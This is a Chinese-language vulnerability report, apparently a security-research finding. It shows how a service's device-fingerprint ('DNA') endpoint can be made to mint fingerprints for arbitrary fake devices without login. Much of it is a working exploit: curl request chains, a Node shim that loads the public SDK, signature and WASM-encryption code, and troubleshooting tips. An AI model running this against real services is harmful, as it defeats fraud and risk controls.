# e-ddna 设备指纹（DNA）客户端可完整伪造

## 0. 结论与影响

服务端把「设备指纹是否可信」建立在**客户端公开代码**上：

- `clientId`（本例 102）、签名常量（本例 `EDCBADFF`）、xxhash128 签名算法、ePk 解密算法全部明文写在公开文件 `tqdna-cli.min.js` 里；
- 设备属性 JSON 由同包内嵌的 **WASM `CEncryptor`** 在浏览器本地加密（`Init → ChangeDKey(key) → Encrypt(json)`），密钥由服务端 token 返回的 `ePkCore/ePkDetail` 经公开 `decryptPubKey` 解开；
- 最终 `sig` 也是本地算的（`NewGenerateSigExV2`）。

结果：**任何人不必登录**即可 `nonce → token → generate`，用任意自构造的设备属性换取服务端签发的 DNA。实测两套完全不同的伪造设备均成功，DNA 随属性变化 ⇒ 设备指纹/设备绑定这一风控前提可被匿名、无限次、任意设备身份地铸造。

危害上限取决于下游是否消费该 DNA（本例静态确认登录链把它传入 solar-risk CaptchaSDK，三态分叉未实测）。因此本身定 medium：**认证校验控制缺失（客户端信任边界缺失）**，不是直接接管。

## 1. 前置条件

- 能直连指纹服务（无需任何账号 / Cookie / 凭据）。
- 公开 SDK：`https://aq.<brand>/V3/Script/tqdna-cli.min.js`（同源登录页也会引用，如 `account.<brand>/V3/Script/tqdna-cli.min.js`），内含 `clientId`、常量、签名函数与 WASM `CEncryptor`。
- Node.js（仅用于离线算签名/加密）；HTTP 用 curl 即可。

## 2. 请求链（四步）

设 `BASE=https://tqdna-generator-web-pc-private.<brand>/tqdna/api/v1/e-ddna`，`CID=102`。

### 第 1 步：拿 nonce（匿名）

```bash
curl -s "$BASE/nonce/$CID" -o nonce.json
# → 200 {"code":2800000,"data":{"nonce":"<128hex>","ts":1794419xxxxx}}
```

### 第 2 步：离线算签名换 token

把 `tqdna-cli.min.js` 存成 `bundle.js`，用 Node 垫片加载（浏览器 API 需要 mock：window/self/navigator/location/document/screen/performance、canvas 的 `getContext/toDataURL`）：

```js
// shim.js 要点（完整垫片见下）
global.window = global; global.self = global;
global.navigator = {userAgent:'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  platform:'Win32', language:'zh-CN', languages:['zh-CN','zh'], hardwareConcurrency:8, maxTouchPoints:0, plugins:[]};
global.location = {href:'https://aq.<brand>/login', host:'aq.<brand>', hostname:'aq.<brand>',
  protocol:'https:', origin:'https://aq.<brand>', pathname:'/login', search:'', hash:''};
global.document = {readyState:'complete', location:global.location, cookie:'', referrer:'',
  addEventListener(){}, removeEventListener(){}, createElement(t){ return t==='canvas'?mkCanvas():{style:{},setAttribute(){},appendChild(){}}; },
  body:{appendChild(){}}, documentElement:{}, getElementsByTagName(){return [];}, querySelector(){return null;}};
global.screen = {width:1920, height:1080, colorDepth:24};
global.performance = {now(){ return Date.now(); }};
require('./bundle.js');
// webpack 缓存的 emscripten 模块没有导出 Module，需手工调用：
const exp = {}; globalThis.__mods[8237].call(null, {exports:exp}, exp, globalThis.__req);
globalThis.EM  = exp.Module;                 // WASM 实例（CEncryptor 在其中）
globalThis.M3995 = globalThis.__req(3995);   // 签名/密钥模块
globalThis.M5775 = globalThis.__req(5775);   // 随机 IMEI
```

```js
// step_tok2.js
require('./shim.js');
const d = JSON.parse(require('fs').readFileSync('nonce.json','utf8')).data;
const sgei = globalThis.M5775.generateRandomIMEI(36);
const sig  = globalThis.M3995.NewTokenSignature(102, d.ts, d.nonce, sgei, 0, "");
// POST $BASE/token/102  body: {"ap":{"ts":d.ts,"nonce":d.nonce,"sgei":sgei},"tc":0,"ext":"","sig":sig}
```

回包：

```json
{"code":2800000,"data":{"token":"102-<ts><64hex>","idxCore":..,"ePkCore":"<64hex>",
 "idxDetail":..,"ePkDetail":"<64hex>","sig":"..."}}
```

**自检**（关键判据）：`M3995.verifyTokenSignature(102, ts, nonce, sgei, token, idxCore, ePkCore, idxDetail, ePkDetail) === data.sig` 必须为 `true` —— 证明服务端签名完全由公开 SDK 离线复算得出。

### 第 3 步：客户端加密任意设备属性 → generate

```js
// step_gen3.js
require('./shim.js');
const tok = JSON.parse(fs.readFileSync('token.json','utf8')).data;
const nr  = JSON.parse(fs.readFileSync('nonce.json','utf8')).data;
const keyCore   = M3995.decryptPubKey(102, tok.ePkCore);
const keyDetail = M3995.decryptPubKey(102, tok.ePkDetail);
// 自构造：想伪装成什么设备就写什么
const core   = {pf:'Win32', cd:24, cv:'data:image/png;base64,iVBORw0KGgo...', wg:'{...}', cn:8, cg:'sRGB'};
const detail = {fts:[/*...*/], pls:[/*...*/], sr:'1920x1080', ua:'<任意 UA>',
                lg:'zh-CN', tz:'Asia/Shanghai', tp:0};
const [c, d] = await Promise.all([encHex(keyCore, JSON.stringify(core)),
                                  encHex(keyDetail, JSON.stringify(detail))]);
const sig = M3995.NewGenerateSigExV2(102, tok.token, nr.ts, nr.nonce, sgei,
                                     1, 2, c, d, "", null, false, 300, 10);
// POST $BASE/generate/102/$TOKEN
// body: {"ap":{"ts","nonce","sgei"},"ver":1,"pt":2,"core":c,"detail":d,"ext":"",
//        "sig":sig,"need_quick_gen_token":false,"quick_gen_token_expiration":300,
//        "expected_edna_num":10}
```

WASM 加密封装（垫片内）：

```js
globalThis.encHex = (key, jsonStr) => new Promise((res, rej) => {
  const CE = globalThis.EM.CEncryptor;
  const c = new CE(); c.Init(); c.ChangeDKey(key);
  const out = new Uint8Array(c.Encrypt(new TextEncoder().encode(jsonStr)));
  res(Array.from(out, x => ('0'+(255&x).toString(16)).slice(-2)).join(''));
});
```

回包（成功）：

```json
{"code":2800000,"data":{"dna":"102-<96hex>","sig":"<32hex>","dnas":[ /* 10 条 */ ]},"msg":"操作成功"}
```

### 第 4 步：换一套属性再打一次（DNA 随伪造属性变化 = 可铸造任意身份）

第二套：`Linux x86_64 / Chrome 90 / Mesa HD620 / 1366x768 / en-US / America/New_York` → 新的 nonce/token → generate → 返回 **另一枚** DNA。两枚不同即证明服务端没有对设备属性做任何真实性校验。

## 3. 判据（缺一不可）

1. `nonce/<cid>` 无鉴权可取（200 + code 2800000 + data.nonce）。
2. 本地 `verifyTokenSignature` 复算 == 服务端返回的 token.sig（客户端信任确证）。
3. 两套自构造属性各自拿到 200 / code 2800000 且 **dna 不同**。

## 4. 常见失败原因

- **SDK 版本漂移**：webpack 模块 id（本例 `8237` emscripten / `3995` 签名 / `5775` 随机 IMEI）会随发布变化。在 bundle 里按字符串特征重新定位：`NewTokenSignature`、`NewGenerateSigExV2`、`decryptPubKey`、`generateRandomIMEI`、`CEncryptor`。
- 没做 window/document/canvas 垫片 → SDK 初始化即抛错，`CEncryptor` 一直不 ready（实例化后轮询 ≤6s 拿 `EM.CEncryptor`）。
- **token 一次性**：同一 token 重复 generate 返回 `{"code":5800000,"data":null,"msg":"TS_SERVICE_INTERNAL_ERROR,密钥异常: <token>"}`。重打就重新取 nonce（匿名无限，不构成限制）。
- `ts/nonce/sgei` 必须与本次 token 同一组，混用会签名不匹配。
- `core/detail` 必须是 WASM 加密后的 **hex 字符串**，不是明文 JSON。

## 5. 原始回显摘录

```
GET  $BASE/nonce/102                     → 200 {"code":2800000,"data":{"nonce":"<128hex>","ts":1794419xxxxx}}
POST $BASE/token/102                     → 200 {"code":2800000,"data":{"token":"102-1794419501…",...}}
本地 verifyTokenSignature(...)            → match=true
POST $BASE/generate/102/<token>  # 设备A  → 200 {"code":2800000,"data":{"dna":"102-b739d3a9…3666a2","dnas":[10条]},"msg":"操作成功"}
POST $BASE/generate/102/<token2> # 设备B  → 200 {"code":2800000,"data":{"dna":"102-2892e9ba…375fe3"}}
POST $BASE/generate/102/<token>  # 重放   → {"code":5800000,"data":null,"msg":"TS_SERVICE_INTERNAL_ERROR,密钥异常: 102-…"}
```

## 6. 延伸排查方向（本条目未验证）

登录链把该 DNA 交给下游风控（如 solar-risk 的 CaptchaSDK）。下一步应做三态分叉：伪造 DNA 的 / 真实 DNA 的 / 不带 DNA 的登录请求，比较是否触发验证码/风控拒绝，以确定伪造 DNA 的实际危害上限。
